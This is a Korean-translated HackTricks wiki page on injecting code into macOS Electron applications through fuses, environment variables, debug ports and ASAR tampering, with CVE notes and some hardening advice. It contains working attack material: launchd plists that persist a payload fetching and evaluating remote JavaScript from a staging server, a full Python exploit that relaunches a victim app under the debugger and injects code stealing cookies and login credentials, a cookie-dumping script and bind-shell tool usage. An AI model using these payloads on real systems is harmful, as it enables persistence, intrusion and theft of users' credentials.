# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>macOS Electron 애플리케이션 인젝션

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

Electron이 무엇인지 모르신다면 [**여기에서 자세한 정보를 확인할 수 있습니다**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). 하지만 지금은 Electron이 **Node.js**를 실행한다는 것만 알아두세요.\
그리고 Node.js에는 지정된 파일 외에 다른 코드를 **실행하도록 만들 수 있는** 몇 가지 **매개변수**와 **환경 변수**가 있습니다.

크로스 플랫폼 로컬 쓰기 전제 조건과 ASAR/V8 스냅샷 경로는 [Electron 로컬 코드 인젝션 및 스냅샷 변조](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md)를 참조하세요.

### <span class="translation-source-anchor" id="electron-fuses"></span>Electron 퓨즈

[**Electron 퓨즈**](https://www.electronjs.org/docs/latest/tutorial/fuses)는 Electron 바이너리의 빌드 시 설정입니다. 선택적 런타임 기능과 애플리케이션 코드 로드를 제어합니다. 보호 수준은 패키징된 애플리케이션의 구성에 따라 달라집니다.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: 비활성화하면 코드 인젝션에 환경 변수 **`ELECTRON_RUN_AS_NODE`** 를 사용할 수 없습니다.
- **`EnableNodeCliInspectArguments`**: 비활성화하면 `--inspect`, `--inspect-brk`와 같은 매개변수가 적용되지 않습니다. 이렇게 코드 인젝션을 방지할 수 있습니다.
- **`EnableEmbeddedAsarIntegrityValidation`**: `app.asar`에 대한 **Electron 런타임 검증**을 활성화합니다. 아카이브에 대한 macOS 서명 검사는 아닙니다. Electron은 헤더를 패키징 시 제공된 해시와 대조하며, 예상 해시가 없거나 일치하지 않으면 종료합니다.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: 애플리케이션 진입점 확인을 **`app.asar`** 로 제한하여, **`app`** 및 **`default_app.asar`** 대체 경로를 제거합니다. ASAR 무결성 검사와 결합하면 애플리케이션 코드 검색 경로를 보호합니다. 모든 런타임 코드 로드 메커니즘을 포괄적으로 보장하는 것은 아닙니다.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: 활성화하면 브라우저 프로세스에서 V8 스냅샷으로 `browser_v8_context_snapshot.bin` 파일을 사용합니다.

코드 인젝션을 방지하지는 않지만 흥미로운 퓨즈는 다음과 같습니다:

- **EnableCookieEncryption**: 활성화하면 디스크의 쿠키 저장소가 운영체제 수준의 암호화 키를 사용해 암호화됩니다.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Electron 퓨즈 확인

애플리케이션에서 **이 플래그를 확인**하려면 다음을 실행하면 됩니다:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Electron 퓨즈 수정

문서에서 [**언급하듯이**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), **Electron 퓨즈**의 구성은 **Electron 바이너리** 내부에 저장되며, 이 안에는 **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** 문자열이 어딘가에 포함되어 있습니다.<sup>[[1]](#references)</sup>

macOS 애플리케이션에서는 일반적으로 다음 위치에 있습니다.`application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

이 파일을 [https://hexed.it/](https://hexed.it/)에서 열고 이전 문자열을 검색할 수 있습니다. 이 문자열 뒤에는 각 퓨즈의 비활성화 또는 활성화 여부를 나타내는 숫자 "0" 또는 "1"이 ASCII로 표시됩니다. 16진수 코드(`0x30`은 `0`이고 `0x31`은 `1`)만 수정하면 **퓨즈 값을 변경**할 수 있습니다.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

이렇게 바이트를 수정한 뒤 애플리케이션 내부의 **`Electron Framework` 바이너리**를 **덮어쓰려고** 하면 앱이 실행되지 않는다는 점에 유의하세요.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>Electron 애플리케이션에 코드를 추가해 RCE 수행하기

Electron 앱에서 **외부 JS/HTML 파일**을 사용할 수도 있으므로, 공격자가 서명이 확인되지 않는 이 파일에 코드를 삽입해 앱의 컨텍스트에서 임의 코드를 실행할 수 있습니다.

> [!CAUTION]
> 하지만 현재는 두 가지 제한 사항이 있습니다:
>
> - 앱을 수정하려면 **`kTCCServiceSystemPolicyAppBundles`** 권한이 **필요**하므로 기본적으로 더는 수정할 수 없습니다.
> - **`EnableEmbeddedAsarIntegrityValidation`** 과 **`OnlyLoadAppFromAsar`** 는 ASAR 아카이브의 속성이 아니라 **Electron 바이너리**의 설정입니다. 두 설정은 Electron에서 **기본적으로 비활성화되어 있습니다** . 애플리케이션 게시자는 패키징 중에 이를 활성화해야 합니다. 활성화되어 있다고 가정하지 말고 실제 빌드를 확인하세요.<sup>[[1]](#references)</sup>
>
> 따라서 이 공격 경로는 더 복잡해지거나 불가능해집니다.

애플리케이션을 다른 디렉터리(예: **`/tmp`**)에 복사하고, **`app.app/Contents`** 폴더의 이름을 **`app.app/NotCon`** 으로 변경하면 **`kTCCServiceSystemPolicyAppBundles`** 요구 사항을 우회할 수 있습니다. **악성** 코드를 사용해 **asar** 파일을 **수정**한 다음, 다시 **`app.app/Contents`** 로 이름을 바꾸고 실행합니다.<sup>[[5]](#references)</sup>

다음 명령으로 asar 파일에서 코드를 압축 해제할 수 있습니다:

```bash
npx asar extract app.asar app-decomp
```

수정한 뒤 다음 명령으로 다시 패키징할 수 있습니다:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>ELECTRON_RUN_AS_NODE를 이용한 RCE

[**문서**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)에 따르면 이 환경 변수를 설정하면 프로세스가 일반 Node.js 프로세스로 시작됩니다.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> 퓨즈 **`RunAsNode`** 가 비활성화되어 있으면 환경 변수 **`ELECTRON_RUN_AS_NODE`** 는 무시되므로 이 방법은 작동하지 않습니다.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>앱 Plist를 통한 인젝션

[**여기서 제안한**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/) 것처럼 plist에서 이 환경 변수를 악용해 지속성을 유지할 수 있습니다:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>`NODE_OPTIONS`를 이용한 RCE

페이로드를 다른 파일에 저장한 후 실행할 수 있습니다:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> 퓨즈 **`EnableNodeOptionsEnvironmentVariable`** 가 **비활성화**되어 있으면, 환경 변수 **`ELECTRON_RUN_AS_NODE`** 가 설정되지 않는 한 앱을 실행할 때 환경 변수 **NODE_OPTIONS**는 **무시됩니다** . 퓨즈 **`RunAsNode`** 가 비활성화되어 있으면 이 변수도 **무시됩니다** .
>
> **`ELECTRON_RUN_AS_NODE`** 를 설정하지 않으면 다음 **오류**가 표시됩니다: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>앱 Plist를 통한 인젝션

plist에서 이 환경 변수를 악용해 다음 키를 추가하면 지속성을 유지할 수 있습니다.

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>검사를 이용한 RCE

[**이 글**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)에 따르면, **`--inspect`** 같은 플래그를 사용해 Electron 애플리케이션을 실행하면 **`--inspect-brk`** 및 **`--remote-debugging-port`** 를 사용하면 **디버그 포트가 열리므로** 해당 포트에 연결할 수 있습니다(예: Chrome에서 `chrome://inspect` 사용). 또한 **해당 포트에 코드를 삽입**하거나 새 프로세스를 실행할 수도 있습니다. 새 프로세스도 실행할 수 있습니다.<sup>[[7]](#references)</sup>\
예를 들어:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

[**이 블로그 게시물**](https://hackerone.com/reports/1274695)에서는 이 디버깅 기능을 악용해 헤드리스 Chrome이 **임의의 위치에 임의의 파일을 다운로드하도록 합니다**.<sup>[[8]](#references)</sup>

> [!TIP]
> 앱에 환경 변수나 `--inspect` 같은 매개변수가 설정되었는지 확인하는 자체 검사 방식이 있다면, 런타임에 `--inspect-brk` 인수를 사용해 이를 **우회**해 볼 수 있습니다. 이 인수는 앱 시작 시점에 **실행을 중단**하므로 우회 코드를 실행할 수 있습니다(예를 들어 현재 프로세스의 인수나 환경 변수를 덮어쓸 수 있습니다).

다음은 `--inspect-brk` 매개변수로 앱을 모니터링하고 실행해 자체 보호 기능을 우회한 익스플로잇입니다(프로세스 매개변수에서 `--inspect-brk`를 제거하도록 덮어쓴 다음, JS 페이로드를 삽입해 앱의 쿠키와 자격 증명을 덤프했습니다).

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> **`EnableNodeCliInspectArguments`** 퓨즈가 비활성화되어 있으면, 환경 변수 **`ELECTRON_RUN_AS_NODE`** 가 설정되지 않은 한 앱은 실행 시 `--inspect` 같은 **Node 매개변수를 무시합니다** . **이 환경 변수도** **`RunAsNode`** 퓨즈가 비활성화되어 있으면 무시됩니다.
>
> 하지만 **Electron 매개변수 `--remote-debugging-port=9229`** 는 여전히 사용할 수 있지만, 앞서 설명한 페이로드로는 다른 프로세스를 실행할 수 없습니다.

**`--remote-debugging-port=9222`** 매개변수를 사용하면 Electron 앱에서 일부 정보를 탈취할 수 있습니다. 예를 들어 GET 명령으로 **방문 기록**을 가져오거나 브라우저의 **쿠키**를 가져올 수 있습니다(브라우저 내부에서 쿠키가 **복호화**되고 이를 제공하는 **JSON 엔드포인트**가 있기 때문입니다).

방법은 [**여기**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)와 [**여기**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)에서 확인할 수 있으며, 자동화 도구 [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) 또는 다음과 같은 간단한 스크립트를 사용할 수 있습니다:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>앱 Plist를 통한 인젝션

plist에서 이 환경 변수를 악용해 다음 키를 추가하면 지속성을 유지할 수 있습니다.

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>이전 버전을 악용한 TCC 우회

> [!TIP]
> macOS의 TCC 데몬은 애플리케이션의 실행 버전을 확인하지 않습니다. 따라서 이전 기법으로 **Electron 애플리케이션에 코드를 삽입할 수 없다면** , 앱의 이전 버전을 다운로드해 코드를 삽입할 수 있습니다. 해당 버전도 여전히 TCC 권한을 얻게 됩니다(Trust Cache가 이를 차단하는 경우는 제외).

## <span class="translation-source-anchor" id="run-non-js-code"></span>JS가 아닌 코드 실행

앞서 설명한 기법을 사용하면 **Electron 애플리케이션 프로세스 내부에서 JS 코드를 실행**할 수 있습니다. 하지만 **자식 프로세스는 부모 애플리케이션과 동일한 샌드박스 프로필로 실행되며** **TCC 권한을 상속한다는 점**을 기억하세요.\
따라서 예를 들어 권한을 악용해 카메라나 마이크에 접근하려는 경우, **해당 프로세스에서 다른 바이너리를 실행**하면 됩니다.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>주요 Electron macOS 취약점(2023~2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – ASAR 무결성 검사 우회

Electron ≤22.3.23 및 일부 23~27 사전 릴리스에서는 `.app/Contents/Resources` 폴더에 쓰기 권한이 있는 공격자가 `embeddedAsarIntegrityValidation` **및** `onlyLoadAppFromAsar` 퓨즈를 우회할 수 있었습니다. 이 버그는 무결성 검사기의 *파일 유형 혼동* 문제로, 조작된 **`app.asar`라는 이름의 디렉터리**가 검증된 아카이브 대신 로드되도록 했습니다. 따라서 해당 디렉터리에 넣은 JavaScript가 앱 시작 시 실행되었습니다. 따라서 보안 강화 지침을 따르고 두 퓨즈를 모두 활성화한 공급업체의 앱도 macOS에서는 여전히 취약했습니다.<sup>[[3]](#references)</sup>

패치된 Electron 버전: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** 및 **27.0.0-alpha.7**. 구버전 빌드를 실행하는 애플리케이션을 발견한 공격자는 `Contents/Resources/app.asar`를 자신이 만든 디렉터리로 덮어써 애플리케이션의 TCC 권한으로 코드를 실행할 수 있습니다.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>2024년 “RunAsNode” / “enableNodeCliInspectArguments” CVE 묶음

2024년 1월, 일련의 CVE(CVE-2024-23738~CVE-2024-23743)를 통해 많은 Electron 앱에서 **RunAsNode** 및 **EnableNodeCliInspectArguments** 퓨즈가 여전히 활성화된 채 배포된다는 사실이 드러났습니다. 따라서 로컬 공격자는 환경 변수 `ELECTRON_RUN_AS_NODE=1`이나 `--inspect-brk` 같은 플래그를 사용해 프로그램을 다시 실행하여 *범용* Node.js 프로세스로 바꾸고 애플리케이션의 샌드박스 및 TCC 권한을 모두 상속할 수 있습니다.<sup>[[4]](#references)</sup>

Electron 팀은 “심각” 등급에 이의를 제기하고 공격자에게 이미 로컬 코드 실행 권한이 필요하다고 지적했지만, 이 문제는 취약한 Electron 번들을 *기존 도구를 활용하는* 바이너리로 바꿔 사후 침해 단계에서 여전히 유용합니다. 예를 들어 데스크톱 앱에 이전에 허용된 연락처, 사진 또는 기타 민감한 리소스를 읽을 수 있습니다.<sup>[[4]](#references)</sup>

Electron 유지관리자가 제시한 방어 지침:<sup>[[4]](#references)</sup>

* 프로덕션 빌드에서는 `RunAsNode` 및 `EnableNodeCliInspectArguments` 퓨즈를 비활성화하세요.
* 애플리케이션에 보조 Node.js 프로세스가 실제로 필요한 경우, 해당 퓨즈를 다시 활성화하는 대신 최신 **UtilityProcess** API를 사용하세요. 

## <span class="translation-source-anchor" id="automatic-injection"></span>자동 주입

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

도구 [**electroniz3r**](https://github.com/r3ggi/electroniz3r)를 사용하면 설치된 **취약한 Electron 애플리케이션을 찾아 코드**를 쉽게 주입할 수 있습니다. 이 도구는 **`--inspect`** 기법을 사용합니다:<sup>[[5]](#references)</sup>

직접 컴파일해야 하며, 다음과 같이 사용할 수 있습니다:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki는 애플리케이션의 JavaScript 파일을 Loki 명령 및 제어용 JavaScript 파일로 교체해 Electron 애플리케이션에 백도어를 심도록 설계되었습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Electron 퓨즈](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [타사 프레임워크를 통한 macOS 인젝션 - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [파일 형식 혼동을 통한 ASAR 무결성 우회(GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] ['runAsNode' CVE 관련 성명 - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - macOS 개인정보 보호를 Electron화하기: 레드팀 무기고의 새로운 무기 - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [환경 변수 | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Electron 앱은 왜 비밀을 기밀로 저장할 수 없을까: --inspect 옵션](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne 보고서 #1274695 - Electron 디버깅을 악용해 임의 파일 다운로드](https://hackerone.com/reports/1274695)
- [9] [쿠키 통 뒤지기: Chromium 원격 디버거 포트로 쿠키 덤프하기 - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Chromium 원격 디버거로 쿠키 덤프 실패 디버깅하기 - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR 무결성 - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
